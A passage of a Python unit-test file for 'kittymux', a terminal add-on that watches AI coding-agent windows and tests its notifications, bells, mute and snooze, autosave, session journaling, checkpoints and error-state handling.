        with mock.patch.object(KS, "_on_agent_notification", return_value=True):
            self.assertTrue(NM().is_notification_filtered("agent"))
        self.assertEqual(calls, [])


class AttentionTests(ScanBase):
    """A bell asks the window manager for attention; where the compositor answers that by FOCUSING the window it is a focus steal."""

    def test_no_bell_when_the_compositor_would_turn_it_into_a_focus_steal(self):
        w = FakeWindow(1, "claude", IDLE)
        with mock.patch("kittymux_layout.hypr_focus_on_activate", return_value=True):
            self.assertIn("steal focus", KS._alert(w))
        self.assertEqual(w.bells, 0)

    def test_the_bell_rings_when_it_is_safe_and_is_rate_limited(self):
        w = FakeWindow(1, "claude", IDLE)
        self.assertEqual(KS._alert(w), "rang")
        self.assertTrue(KS._alert(w).startswith("skipped: this window rang less than"))
        self.assertEqual(w.bells, 1)

    def test_the_user_can_force_it_and_a_focused_window_never_rings(self):
        w = FakeWindow(1, "claude", IDLE)
        open(os.path.join(self.state, "attention-on"), "w").close()
        with mock.patch("kittymux_layout.hypr_focus_on_activate", return_value=True):
            self.assertEqual(KS._alert(w), "rang")
        f = FakeWindow(2, "claude", IDLE, focused=True)
        self.assertEqual(KS._alert(f), "skipped: you are looking at it")

    def test_the_decision_is_recorded_with_its_reason(self):
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        KS.scan_all()
        w.screen = PERMISSION
        with mock.patch("kittymux_layout.hypr_focus_on_activate", return_value=True), mock.patch.object(KS, "_notify", return_value="sent"):
            KS.scan_all()
        att = [e for e in vars(KS._RT)["decisions"] if e["kind"] == "attention"]
        self.assertEqual(len(att), 1)
        self.assertIn("focus_on_activate", att[0]["outcome"])
        self.assertEqual(w.bells, 0)


class ChangesHookTests(ScanBase):
    """Runs starting and ending trigger the detached checkpoint helper — never on first sight, never in a flood."""

    def setUp(self):
        super().setUp()
        vars(KS._RT).pop("changes", None)
        self.popen = mock.patch("kittymux_scan.subprocess.Popen")
        self.pm = self.popen.start()
        self.pm.return_value.poll.return_value = None                      # "still running"
        self.env4 = mock.patch.dict(os.environ, {"KITTYMUX_CHANGES": "1"})
        self.env4.start()
        self.w = FakeWindow(1, "claude", IDLE)
        self.w.cwd_of_child = "/work/repo"
        self.add(self.w)

    def tearDown(self):
        self.env4.stop()
        self.popen.stop()
        super().tearDown()

    def kinds(self):
        return [c.args[0][c.args[0].index("checkpoint") + 1] for c in self.pm.call_args_list if "checkpoint" in c.args[0]]

    def test_a_run_starting_and_ending_start_and_finish_a_checkpoint(self):
        t = [1000.0]
        with mock.patch.object(KS.time, "monotonic", lambda: t[0]):
            KS.scan_all()                                                  # first sight: idle
            self.w.screen = WORKING
            KS.scan_all()
            self.assertEqual(self.kinds(), ["start"])
            self.w.screen = IDLE
            t[0] += 10
            KS.scan_all()
            KS.scan_all()
        self.assertEqual(self.kinds(), ["start", "finish"])
        argv = self.pm.call_args_list[0].args[0]
        self.assertEqual(argv[argv.index("--cwd") + 1], "/work/repo")
        self.assertEqual(argv[argv.index("--window") + 1], "1")
        self.assertEqual(argv[argv.index("--pid") + 1], str(os.getpid()))
        self.assertEqual(self.pm.call_args_list[0].kwargs["start_new_session"], True)

    def test_first_sight_of_a_window_that_is_already_working_starts_nothing(self):
        self.w.screen = WORKING
        KS.scan_all()
        self.assertEqual(self.kinds(), [])                                 # we did not see the run begin: the summary will compare with HEAD

    def test_a_waiting_run_that_resumes_is_not_a_new_run(self):
        t = [1000.0]
        with mock.patch.object(KS.time, "monotonic", lambda: t[0]):
            KS.scan_all()
            self.w.screen = WORKING
            KS.scan_all()
            self.w.screen = PERMISSION
            t[0] += 10
            KS.scan_all()                                                  # working → waiting: the summary so far
            self.w.screen = WORKING
            t[0] += 10
            KS.scan_all()                                                  # waiting → working: the SAME run (no second baseline)
        self.assertEqual(self.kinds(), ["start", "finish"])

    def test_off_switches_missing_directory_and_the_concurrency_and_gap_limits(self):
        with mock.patch.dict(os.environ, {"KITTYMUX_CHANGES": "0"}):
            self.assertEqual(KS._checkpoint(self.w, "start", 1.0), "off")
        open(os.path.join(self.state, "changes-off"), "w").close()
        self.assertEqual(KS._checkpoint(self.w, "start", 1.0), "off")
        os.unlink(os.path.join(self.state, "changes-off"))
        self.w.cwd_of_child = ""
        self.assertEqual(KS._checkpoint(self.w, "start", 1.0), "no directory")
        self.w.cwd_of_child = "/work/repo"
        self.assertEqual(KS._checkpoint(self.w, "start", 100.0), "started start")
        self.assertEqual(KS._checkpoint(self.w, "start", 101.0), "too soon")        # the same (window, kind) inside the gap
        self.assertEqual(KS._checkpoint(self.w, "finish", 101.0), "started finish")
        other = FakeWindow(2, "claude", IDLE)
        other.cwd_of_child = "/w2"
        self.assertEqual(KS._checkpoint(other, "start", 102.0), "busy")             # two helpers already running

    def test_a_failing_spawn_never_breaks_the_scan(self):
        self.pm.side_effect = OSError("no fork")
        self.assertEqual(KS._checkpoint(self.w, "start", 1.0), "error")


class AgeRefreshTests(ScanBase):
    """A tab showing "waiting 5m" must be redrawn now and then, or the minutes never tick."""

    def setUp(self):
        super().setUp()
        vars(KS._RT).pop("age_refresh", None)
        self.redraws = []
        self.tm = object()
        self.p1 = mock.patch.object(KS, "_tab_manager", lambda w: self.tm)
        self.p2 = mock.patch.object(KS, "refresh_bar", lambda tm: self.redraws.append(tm))
        self.p1.start()
        self.p2.start()

    def tearDown(self):
        self.p2.stop()
        self.p1.stop()
        super().tearDown()

    def test_a_waiting_tab_is_redrawn_every_age_refresh_even_when_nothing_changed(self):
        w = FakeWindow(1, "claude", IDLE)
        self.add(w)
        t = [1000.0]
        with mock.patch.object(KS.time, "monotonic", lambda: t[0]):
            KS.scan_all()
            w.screen = PERMISSION
            KS.scan_all()                                           # the change itself: a redraw
            n = len(self.redraws)
            t[0] += 5
            KS.scan_all()
            self.assertEqual(len(self.redraws), n)                  # quiet, inside the interval: no redraw
            t[0] += KS.AGE_REFRESH
            KS.scan_all()
            self.assertEqual(len(self.redraws), n + 1)              # the interval passed: one redraw so "5m" can become "6m"

    def test_an_idle_tab_never_triggers_age_redraws(self):
        self.add(FakeWindow(1, "claude", IDLE))
        t = [1000.0]
        with mock.patch.object(KS.time, "monotonic", lambda: t[0]):
            KS.scan_all()
            n = len(self.redraws)
            for _ in range(5):
                t[0] += KS.AGE_REFRESH + 1
                KS.scan_all()
        self.assertEqual(len(self.redraws), n)


class PspErrorTests(ScanBase):
    """OSC 7501 `error` is its own state: the message stays, a quiet screen is not "done", a busy screen is not left "working"."""

    def report(self, msg="build failed"):
        return {"kittymux_psp": json.dumps({"state": "error", "msg": msg, "t": time.time()})}

    def test_a_quiet_screen_shows_the_error_and_keeps_the_message(self):
        w = FakeWindow(1, "claude", WORKING, title="claude: build")
        w.user_vars = {}
        self.add(w)
        KS.scan_window(w, 100.0)
        self.assertEqual(KS._RT.verdicts["1"]["state"], "working")
        w.user_vars = self.report()
        w.screen = IDLE
        KS.scan_window(w, 101.0)
        v = KS._RT.verdicts["1"]
        self.assertEqual(v["state"], "error")
        self.assertIn("build failed", v["reason"])
        self.assertIn("OSC 7501", v["why"])
        KS.scan_window(w, 120.0)                                         # past the completion settle: still not "done"
        self.assertEqual(KS._RT.verdicts["1"]["state"], "error")
        events = KS._inbox().load(self.state)
        self.assertIn("error", [e["kind"] for e in events])
        self.assertNotIn("done", [e["kind"] for e in events])
        self.assertIn("build failed", next(e["body"] for e in events if e["kind"] == "error"))

    def test_a_busy_screen_shows_the_error(self):
        w = FakeWindow(1, "claude", WORKING)
        w.user_vars = {}
        self.add(w)
        KS.scan_window(w, 100.0)
        w.user_vars = self.report("still broken")
        KS.scan_window(w, 101.0)                                         # the spinner is still on screen
        self.assertEqual(KS._RT.verdicts["1"]["state"], "error")
        self.assertIn("still broken", KS._RT.verdicts["1"]["reason"])

    def test_it_notifies_as_an_error_not_a_completion(self):
        w = FakeWindow(1, "claude", WORKING, title="build the thing")
        w.user_vars = {}
        self.add(w)
        KS.scan_window(w, 100.0)
        w.user_vars = self.report("build failed")
        w.screen = IDLE
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"}), \
             mock.patch("kittymux_scan.shutil.which", return_value="notify-send"), \
             mock.patch("kittymux_notices.show", return_value=("", None)) as show:
            KS.scan_window(w, 101.0)
        self.assertEqual(show.call_count, 1)
        argv = show.call_args[0][1]
        joined = " ".join(argv)
        self.assertIn("reported an error", joined)
        self.assertIn("build failed", joined)
        self.assertNotIn("finished", joined)

    def test_first_sight_of_an_error_is_not_replayed(self):
        w = FakeWindow(1, "claude", IDLE)
        w.user_vars = self.report()
        self.add(w)
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"}), \
             mock.patch("kittymux_scan.shutil.which", return_value="notify-send"), \
             mock.patch("kittymux_scan.subprocess.Popen") as popen:
            KS.scan_window(w, 100.0)
        popen.assert_not_called()
        self.assertEqual(KS._RT.verdicts["1"]["state"], "error")
        self.assertEqual(KS._inbox().load(self.state), [])

    def test_a_mute_holds_the_popup_and_the_error_still_reaches_the_inbox(self):
        w = FakeWindow(1, "claude", WORKING, title="build")
        w.user_vars = {}
        self.add(w)
        KS.scan_window(w, 100.0)
        with open(os.path.join(self.state, "notify-mute-until"), "w") as f:
            f.write(str(time.time() + 600))
        w.user_vars = self.report("build failed")
        w.screen = IDLE
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"}), \
             mock.patch("kittymux_scan.shutil.which", return_value="notify-send"), \
             mock.patch("kittymux_scan.subprocess.Popen") as popen:
            KS.scan_window(w, 101.0)
        popen.assert_not_called()
        events = [e for e in KS._inbox().load(self.state) if e["kind"] == "error"]
        self.assertEqual(len(events), 1)
        self.assertIn("build failed", events[0]["body"])

    def test_a_new_error_message_is_announced_and_the_same_one_is_not(self):
        w = FakeWindow(1, "claude", WORKING, title="build")
        w.user_vars = {}
        self.add(w)
        KS.scan_window(w, 100.0)
        vars(KS._RT).pop("notify_log", None)
        KS._RT.notified.clear()
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"}), \
             mock.patch("kittymux_scan.shutil.which", return_value="notify-send"), \
             mock.patch("kittymux_notices.show") as show:
            w.user_vars = self.report("build failed")
            w.screen = IDLE
            KS.scan_window(w, 101.0)
            self.assertEqual(show.call_count, 1)
            KS.scan_window(w, 102.0)                                 # the same report, still error
            self.assertEqual(show.call_count, 1)
            w.screen = PERMISSION
            w.user_vars = {}
            KS.scan_window(w, 103.0)                                 # a prompt outranks the error
            self.assertNotEqual(KS._RT.verdicts["1"]["state"], "error")
            w.user_vars = self.report("build failed")
            w.screen = IDLE
            KS.scan_window(w, 104.0)                                 # the same report again: not a new one
            self.assertEqual(KS._RT.verdicts["1"]["state"], "error")
            self.assertEqual(show.call_count, 2)  # the prompt replaced the first error
            KS._RT.notify_log.clear()                                # (a stand-in helper never says a notice is up: each counts as new)
            w.user_vars = self.report("tests failed")
            KS.scan_window(w, 105.0)
            self.assertEqual(show.call_count, 3)

    def test_only_going_to_a_pane_counts_as_having_looked(self):
        for start, auto in ((True, True), (False, None)):
            with self.subTest(focused_when_it_came=start):
                w = FakeWindow(1 if start else 2, "claude", IDLE, title="build")
                self.add(w)
                KS.scan_window(w, 100.0)
                w.is_focused = start
                KS._announce(w, "error", "claude", "agent", f"failed {start}")
                w.is_focused = True
                KS.scan_window(w, 101.0)
                event = [e for e in KS._inbox().load(self.state) if e["w"] == str(w.id)][0]
                self.assertEqual((event["status"], event.get("ack_auto")), ("read", auto))

    def test_a_text_only_error_does_not_swallow_the_osc_notification(self):
        w = FakeWindow(1, "claude", IDLE, title="build")
        self.add(w)
        KS.scan_window(w, 100.0)                                     # first sight, so the next announce is allowed
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"}), \
             mock.patch("kittymux_scan.shutil.which", return_value="notify-send"), \
             mock.patch("kittymux_notices.show", return_value=("", None)) as show:
            quiet = KS._announce(w, "error", "claude", "agent", "mentioned in the log")
            self.assertEqual(quiet, "inbox only")
            show.assert_not_called()
            original_id = KS._inbox().load(self.state)[0]["id"]
            outcome = KS._announce(w, "error", "claude", "agent", "build failed", tag="psp")
        self.assertNotIn("merged", outcome)
        self.assertEqual(show.call_count, 1)
        event = KS._inbox().load(self.state)[0]
        self.assertEqual((event["id"], event["body"], event["count"]), (original_id, "build failed", 2))
        self.assertEqual(show.call_args.args[1][9], original_id)  # the notification hint must resolve to the stored event


class QuietTests(ScanBase):
    """`kittymux notify mute` and `kittymux snooze`: quiet the interruption, never lose the news."""

    def setUp(self):
        super().setUp()
        self.w = FakeWindow(1, "claude", "")
        self.w.user_vars = {}
        self.popen = mock.patch("kittymux_scan.subprocess.Popen")
        self.popen_mock = self.popen.start()
        self.which = mock.patch("kittymux_scan.shutil.which", return_value="x")
        self.which.start()
        self.env3 = mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"})                 # ScanBase switches popups off; these tests are about WHY they are held back
        self.env3.start()
        vars(KS._RT).pop("notify_log", None)
        KS._RT.notified.clear()

    def tearDown(self):
        self.env3.stop()
        self.which.stop()
        self.popen.stop()
        super().tearDown()

    def mute(self, seconds):
        with open(os.path.join(self.state, "notify-mute-until"), "w") as f:
            f.write(str(time.time() + seconds))

    def test_a_global_mute_holds_back_the_popup_with_a_reason_until_it_expires(self):
        self.mute(600)
        self.assertEqual(KS._notify(self.w, "waiting", "q"), "suppressed: muted (kittymux notify unmute); the event is in the inbox")
        self.popen_mock.assert_not_called()
        self.mute(-1)                                                                  # expired
        self.assertEqual(KS._notify(self.w, "waiting", "q"), HANDED)

    def test_a_snoozed_window_is_quiet_and_only_that_window(self):
        import kittymux_quiet
        kittymux_quiet.set_snooze(self.state, os.getpid(), 1, 600)
        other = FakeWindow(2, "claude", "")
        self.assertTrue(KS._notify(self.w, "waiting", "q").startswith("suppressed: this window is snoozed"))
        self.assertEqual(KS._notify(other, "waiting", "q"), HANDED)
        kittymux_quiet.clear_snooze(self.state, os.getpid(), 1)
        self.assertEqual(KS._notify(self.w, "waiting", "q"), HANDED)

    def test_the_windows_own_user_variable_is_not_a_snooze(self):
        self.w.user_vars = {"kittymux_snooze_until": str(time.time() + 600)}          # any program can set this itself: it must not silence its own popup
        self.assertEqual(KS._notify(self.w, "waiting", "q"), HANDED)

    def test_the_bell_is_skipped_too(self):
        self.mute(600)
        self.assertTrue(KS._alert(self.w).startswith("skipped: muted"))
        self.assertEqual(self.w.bells, 0)

    def test_a_muted_event_is_still_in_the_inbox(self):
        self.add(self.w)
        self.mute(600)
        KS.scan_all()
        self.w.screen = PERMISSION
        KS.scan_all()
        ev = KS._inbox().load(self.state)
        self.assertEqual([(e["kind"], e["severity"]) for e in ev], [("permission", "needs-you")])
        self.popen_mock.assert_not_called()                                              # nothing popped up, nothing lost


class AutosaveTests(ScanBase):
    def setUp(self):
        super().setUp()
        vars(KS._RT).pop("autosave", None)
        self.k.boss.listening_on = "unix:/tmp/mykitty-9"
        self.popen = mock.patch.object(KS.subprocess, "Popen")
        self.popen_mock = self.popen.start()

    def tearDown(self):
        self.popen.stop()
        super().tearDown()

    def test_the_first_look_is_a_baseline_not_a_save(self):
        self.assertEqual(KS._maybe_autosave(1000.0, [1, 2]), "baseline")
        self.popen_mock.assert_not_called()

    def test_a_change_saves_once_it_has_settled_and_only_once(self):
        KS._maybe_autosave(1000.0, [1, 2])
        self.assertEqual(KS._maybe_autosave(1010.0, [1, 2, 3]), "idle")                    # a new window: wait for it to settle
        self.assertEqual(KS._maybe_autosave(1015.0, [1, 2, 3]), "idle")
        self.assertEqual(KS._maybe_autosave(1070.0, [1, 2, 3]), "started")                  # settled AND the minimum gap has passed
        argv = self.popen_mock.call_args[0][0]
        self.assertEqual(argv[-2:], ["sessions", "autosave"])
        self.assertEqual(self.popen_mock.call_args[1]["env"]["KITTYMUX_TARGET"], "unix:/tmp/mykitty-9")
        self.assertEqual(KS._maybe_autosave(1080.0, [1, 2, 3]), "idle")
        self.assertEqual(self.popen_mock.call_count, 1)

    def test_rapid_changes_are_debounced_into_one_save(self):
        KS._maybe_autosave(1000.0, [1])
        for i, t in enumerate(range(1010, 1060, 5)):                                          # a window opens every 5 s for 50 s
            KS._maybe_autosave(float(t), list(range(i + 2)))
        self.assertEqual(self.popen_mock.call_count, 0)                                       # never stable for 20 s yet
        self.assertEqual(KS._maybe_autosave(1085.0, list(range(11))), "started")          # the set has been stable since 1055

    def test_a_periodic_save_catches_cwd_and_agent_drift(self):
        KS._maybe_autosave(1000.0, [1, 2])
        self.assertEqual(KS._maybe_autosave(1000.0 + KS.AUTOSAVE_PERIOD + 1, [1, 2]), "started")

    def test_off_switches_and_no_windows(self):
        KS._maybe_autosave(1000.0, [1])
        with mock.patch.dict(os.environ, {"KITTYMUX_AUTOSAVE": "0"}):
            self.assertEqual(KS._maybe_autosave(1000.0 + KS.AUTOSAVE_PERIOD + 1, [1]), "idle")
        open(os.path.join(self.state, "autosave-off"), "w").close()
        self.assertEqual(KS._maybe_autosave(1000.0 + 2 * KS.AUTOSAVE_PERIOD + 2, [1]), "idle")
        os.unlink(os.path.join(self.state, "autosave-off"))
        self.assertEqual(KS._maybe_autosave(1000.0 + 3 * KS.AUTOSAVE_PERIOD + 3, []), "idle")   # nothing to save

    def test_a_missing_socket_never_raises(self):
        KS._maybe_autosave(1000.0, [1])
        self.k.boss.listening_on = ""
        self.assertEqual(KS._maybe_autosave(1000.0 + KS.AUTOSAVE_PERIOD + 1, [1]), "no socket")


class JournalIntegrationTests(ScanBase):
    SID = "0a1b2c3d-0000-4000-8000-000000000001"

    def setUp(self):
        super().setUp()
        self.claude = tempfile.mkdtemp()
        os.makedirs(os.path.join(self.claude, "sessions"))
        with open(os.path.join(self.claude, "sessions", "424242.json"), "w") as f:
            json.dump({"pid": 424242, "sessionId": self.SID, "cwd": "/w/a"}, f)
        self._env2 = mock.patch.dict(os.environ, {"KITTYMUX_CLAUDE_HOME": self.claude})
        self._env2.start()

    def tearDown(self):
        self._env2.stop()
        super().tearDown()

    def agent_window(self, wid=1, screen="idle", cmdline=("claude", "--model", "x")):
        w = FakeWindow(wid, "claude", screen)
        w.child = types.SimpleNamespace(child_fd=None, foreground_processes=[{"pid": 424242, "cmdline": list(cmdline)}])
        w.cwd_of_child = "/w/a"
        self.add(w)
        return w

    def records(self):
        import kittymux_journal as J
        return J.load(self.state)

    def test_an_agent_window_is_journaled_with_its_session_id_command_and_cwd(self):
        w = self.agent_window()
        KS.scan_window(w, 1.0)
        KS._journal_tick(self.k.boss, {"1"}, 1000.0)
        rec = self.records()["claude:" + self.SID]
        self.assertEqual((rec["cwd"], rec["argv"], rec["kitty_pid"], rec["wid"]), ("/w/a", ["claude", "--model", "x"], os.getpid(), 1))

    def test_state_changes_feed_turns_and_working_time(self):
        w = self.agent_window(screen="")
        KS.scan_window(w, 1.0)
        rec = lambda: KS._journal_rt()["recs"]["claude:" + self.SID]
        with mock.patch.object(KS.time, "time", return_value=1000.0):
            KS._journal_note(w, "working")
        with mock.patch.object(KS.time, "time", return_value=1090.0):
            KS._journal_note(w, "done")
        self.assertEqual((rec()["turns"], rec()["work_s"]), (1, 90))

    def test_agent_exit_in_a_live_window_closes_its_journal_record(self):
        w = self.agent_window()
        KS.scan_window(w, 1.0)
        KS._journal_tick(self.k.boss, {"1"}, 1000.0)
        with mock.patch.object(KS, "agent_of", return_value=None):
            KS.scan_window(w, 2.0)
        KS._journal_tick(self.k.boss, {"1"}, 1010.0)
        rec = self.records()["claude:" + self.SID]
        self.assertFalse(rec["open"])
        import kittymux_journal as J
        self.assertFalse(J.is_running(rec))
        self.assertTrue(J.recoverable(J.entries({"session": rec}, 1020.0, 3600.0)))

    def test_transient_resume_identification_miss_keeps_a_live_agent_key(self):
        w = self.agent_window()
        KS.scan_window(w, 1.0)
        key = KS._journal_rt()["keys"]["1"]
        with mock.patch("kittymux_resume.identify", return_value=None):
            KS._journal_note(w, "idle", 1000.0)
        self.assertEqual(KS._journal_rt()["keys"]["1"], key)

    def test_a_closed_window_is_marked_closed_and_the_file_survives(self):
        w = self.agent_window()
        KS.scan_window(w, 1.0)
        KS._journal_tick(self.k.boss, {"1"}, 1000.0)
        self.k.boss.all_windows.clear()
        KS._journal_tick(self.k.boss, set(), 1010.0)
        self.assertFalse(self.records()["claude:" + self.SID]["open"])

    def test_writes_are_coalesced(self):
        w = self.agent_window()
        KS.scan_window(w, 1.0)
        with mock.patch("kittymux_journal.flush", return_value=True) as flush:
            for t in (1000.0, 1001.0, 1002.0, 1003.0):
                KS._journal_note(w, "working" if t % 2 else "idle", t)
                KS._journal_tick(self.k.boss, {"1"}, t)
            self.assertEqual(flush.call_count, 1)                                         # JOURNAL_FLUSH_GAP
            KS._journal_note(w, "done", 1010.0)
            KS._journal_tick(self.k.boss, {"1"}, 1010.0)
            self.assertEqual(flush.call_count, 2)

    def test_a_quiet_running_agents_last_seen_still_reaches_disk(self):
        w = self.agent_window()
        KS.scan_window(w, 1.0)
        KS._RT.verdicts["1"]["agent"] = "claude"
        KS._journal_tick(self.k.boss, {"1"}, 1000.0)
        first = self.records()["claude:" + self.SID]["last"]
        KS._journal_tick(self.k.boss, {"1"}, 1030.0)                                   # inside the heartbeat: nothing to write
        self.assertEqual(self.records()["claude:" + self.SID]["last"], first)
        KS._journal_tick(self.k.boss, {"1"}, 1100.0)                                   # a beat later, with no state change at all
        self.assertEqual(self.records()["claude:" + self.SID]["last"], 1100)

    def test_off_switch_records_nothing_and_a_non_agent_window_is_ignored(self):
        w = self.agent_window()
        with mock.patch.dict(os.environ, {"KITTYMUX_JOURNAL": "0"}):
            KS.scan_window(w, 1.0)
            KS._journal_tick(self.k.boss, {"1"}, 1000.0)
        self.assertEqual(self.records(), {})

    def test_a_window_without_an_agent_process_is_ignored(self):
        plain = FakeWindow(2, "claude", "")
        plain.child = types.SimpleNamespace(child_fd=None, foreground_processes=[{"pid": 5, "cmdline": ["zsh"]}])
        self.add(plain)
        KS.scan_window(plain, 1.0)
        KS._journal_tick(self.k.boss, {"2"}, 2000.0)
        self.assertEqual(self.records(), {})

    def test_a_failing_journal_never_breaks_the_scan(self):
        w = self.agent_window()
        with mock.patch("kittymux_journal.observe", side_effect=RuntimeError("boom")):
            KS.scan_window(w, 1.0)
            KS._journal_tick(self.k.boss, {"1"}, 1000.0)


class FalseCompletionTests(ScanBase):
    """Codex 'finished' notifications while it was still working."""

    def run_screens(self, steps, hook=None, agent="codex"):
        """steps: [(seconds_from_start, screen_text)] → how many 'done' notifications fired."""
        w = FakeWindow(1, agent, steps[0][1])
        self.add(w)
        if hook is not None:
            with open(KS._panes_path(), "w") as f:
                json.dump({"1": hook}, f)
        with mock.patch.object(KS, "_notify") as notify:
            for t, text in steps:
                w.screen = text
                with mock.patch.object(KS.time, "monotonic", return_value=1000.0 + t):
                    KS.scan_all()
        return [c for c in notify.call_args_list if c[0][1] == "done"]

    WORKING = "• Working (20s • esc to interrupt)\n› \n"

    def test_a_blink_of_the_working_line_is_not_a_completion(self):
        steps = [(0, self.WORKING), (20, self.WORKING), (20.5, IDLE), (23, IDLE), (24, self.WORKING), (30, self.WORKING)]
        self.assertEqual(self.run_screens(steps), [])

    def test_staying_idle_is_a_completion_and_notifies_once(self):
        steps = [(0, self.WORKING), (80, self.WORKING)] + [(82 + i, IDLE) for i in range(0, 14)]      # a long run, then it stays quiet
        self.assertEqual(len(self.run_screens(steps)), 1)

    def test_a_stop_hook_makes_a_finish_authoritative_so_20_seconds_is_enough(self):
        w = FakeWindow(1, "claude", self.WORKING)
        self.add(w)
        panes = {"1": {"status": "working", "ts_status": 1000.0}}
        with mock.patch.object(KS, "_notify") as notify, mock.patch.object(KS, "_panes", return_value=panes):
            for t, text in ((0, self.WORKING), (20, self.WORKING)):
                w.screen = text
                with mock.patch.object(KS.time, "monotonic", return_value=1000.0 + t):
                    KS.scan_all()
            w.screen = IDLE
            panes["1"] = {"status": "done", "ts_status": 1021.0}                 # the agent's Stop hook
            for t in (21, 23, 29):
                with mock.patch.object(KS.time, "monotonic", return_value=1000.0 + t):
                    KS.scan_all()
        done = [c for c in notify.call_args_list if c[0][1] == "done"]
        self.assertEqual(len(done), 1)
        ev = [e for e in KS._inbox().load(self.state) if e["kind"] == "done"][0]
        self.assertEqual((ev["confidence"], ev["sources"]), ("high", ["agent"]))

    def test_a_leftover_hook_status_does_not_turn_a_gap_into_a_completion(self):
        # a window user var from a previous agent: waiting, hours old, no message
        old_hook = {"status": "waiting", "msg": "", "ts_status": 1.0}
        self.assertEqual(self.run_screens([(0, IDLE), (3, IDLE), (12, IDLE), (20, IDLE)], hook=old_hook), [])
        self.assertEqual(KS._RT.verdicts["1"]["state"], "idle")

    def test_the_title_in_a_notification_has_no_spinner_or_agent_prefix(self):
        w = FakeWindow(4, "codex", "", title="⠸ Codex: Review promotion and reader PRs | kitsu-lab")
        with mock.patch.dict(os.environ, {"KITTYMUX_NOTIFY": "1"}), mock.patch.object(KS.shutil, "which", return_value="x"), \
                mock.patch("kittymux_notices.show", return_value=("", None)) as show:
            KS._notify(w, "done", "", "codex")
        self.assertEqual(show.call_args[0][1][7], "Review promotion and reader PRs | kitsu-lab finished")


class DebugLogTests(ScanBase):
    def test_the_debug_log_is_capped(self):
        with mock.patch.dict(os.environ, {"KITTYMUX_DEBUG": "1"}):
            for i in range(300):
                try:
                    raise ValueError(f"boom {i} " + "y" * 300)
                except ValueError:
                    KS._debug()
        self.assertLess(os.path.getsize(os.path.join(KS.state_dir(), "scan-debug.log")), 70 * 1024)
        self.assertIn("boom 299", open(os.path.join(KS.state_dir(), "scan-debug.log"), encoding="utf-8").read())


if __name__ == "__main__":
    unittest.main()


class ClosedEventsTests(unittest.TestCase):
    """A vanished tab leaves no record in kitty. The scanner's `closed` decisions are the evidence: which agent, what it was doing, and how many went together."""

    def seen(self):
        return {"2": {"agent": "devin", "state": "working", "tab": 5, "last": 100.0},
                "6": {"agent": "codex", "state": "working", "tab": 5, "last": 100.0},
                "9": {"agent": "claude", "state": "idle", "tab": 7, "last": 100.0}}

    def test_a_tab_closing_is_two_events_that_know_they_went_together(self):
        seen = self.seen()
        evs = KS.closed_events(seen, {"9"}, 101.5)
        self.assertEqual({e["w"] for e in evs}, {"2", "6"})
        for e in evs:
            self.assertEqual((e["together"], e["same_tab"], e["last_state"], e["seen_ago"]), (2, 2, "working", 1.5))
        self.assertEqual(set(seen), {"9"}, "closed windows are forgotten, live ones kept")

    def test_one_agent_quitting_alone_is_one_event(self):
        evs = KS.closed_events(self.seen(), {"2", "6"}, 101.0)
        self.assertEqual([(e["agent"], e["together"], e["same_tab"]) for e in evs], [("claude", 1, 1)])

    def test_nothing_closed_nothing_said_and_a_second_call_is_quiet(self):
        seen = self.seen()
        self.assertEqual(KS.closed_events(seen, {"2", "6", "9"}, 101.0), [])
        KS.closed_events(seen, set(), 101.0)
        self.assertEqual(KS.closed_events(seen, set(), 102.0), [])


class AgentsFileTests(ScanBase):
    def test_tab_and_agent_snapshots_share_one_spec_per_window(self):
        w = FakeWindow(19, "claude", WORKING)
        self.add(w)
        tab = mock.MagicMock(id=1, name="test", active_window=w)
        tab.__iter__.return_value = iter([w])
        self.k.boss.os_window_map = {1: types.SimpleNamespace(tabs=[tab])}
        KS._RT.verdicts["19"] = {"agent": "claude", "state": "working"}
        with mock.patch.object(KS, "_agent_spec", wraps=KS._agent_spec) as spec, mock.patch("kittymux_tabsnap.publish") as publish:
            KS._publish_agents(self.k.boss)
            spec.assert_called_once_with(w)
            self.assertEqual(publish.call_args.args[2][0]["tabs"][0]["windows"][0]["agent"], "claude")

    """The scanner publishes the same states the resolver decided, and does not rewrite the file when they hold."""

    def test_working_waiting_done_and_error_each_rewrite_the_file(self):
        w = FakeWindow(19, "claude", WORKING, title="Port the configs")
        w.user_vars = {}
        w.progress = types.SimpleNamespace(percent=42, state=types.SimpleNamespace(name="set"))
        self.add(w)
        path = os.path.join(self.state, "agents.json")

        def scan(t, screen=None, variables=None):
            if screen is not None:
                w.screen = screen
            if variables is not None:
                w.user_vars = variables
            with mock.patch.object(KS.time, "monotonic", return_value=t):
                KS.scan_all()
            with open(path, encoding="utf-8") as handle:
                return json.load(handle)

        doc = scan(100.0)
        row = doc["agents"][0]
        self.assertEqual(row["state"], "working")
        self.assertEqual(row["progress"], 0.42)
        self.assertEqual(row["source"], "agent")
        self.assertEqual(row["brand"], "claude")
        self.assertEqual(row["title"], "Port the configs")
        self.assertEqual(row["action"], {"op": "jump", "pid": os.getpid(), "w": "19"})
        self.assertIsNone(row["question"])
        self.assertIsNone(row["error"])
        self.assertIsNone(row["limit_reset"])
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        with mock.patch("kittymux_agentsnap.os.replace") as replace:
            scan(100.2)
        replace.assert_not_called()

        self.assertEqual(scan(101.0, PERMISSION)["agents"][0]["state"], "waiting")
        self.assertIn("proceed", scan(101.0, PERMISSION)["agents"][0]["question"].lower())
        self.assertEqual(scan(102.0, WORKING)["agents"][0]["state"], "working")
        self.assertEqual(scan(150.0, IDLE)["agents"][0]["state"], "done")
        report = {"kittymux_psp": json.dumps({"state": "error", "msg": "build failed", "t": 1})}
        doc = scan(151.0, IDLE, report)
        self.assertEqual(doc["agents"][0]["state"], "error")
        self.assertEqual(doc["agents"][0]["error"], "build failed")
        self.assertIsNone(doc["agents"][0]["question"])
        for name in ("working", "waiting", "done", "idle", "limited", "error"):
            self.assertIn(name, doc["counts"])
        self.assertEqual(doc["counts"]["error"], 1)
        self.assertFalse([n for n in os.listdir(self.state) if n.endswith(".tmp")])

    def test_a_tool_prompt_does_not_become_an_agent_row(self):
        w = FakeWindow(4, None, "[sudo] password for zork: ")
        self.add(w)
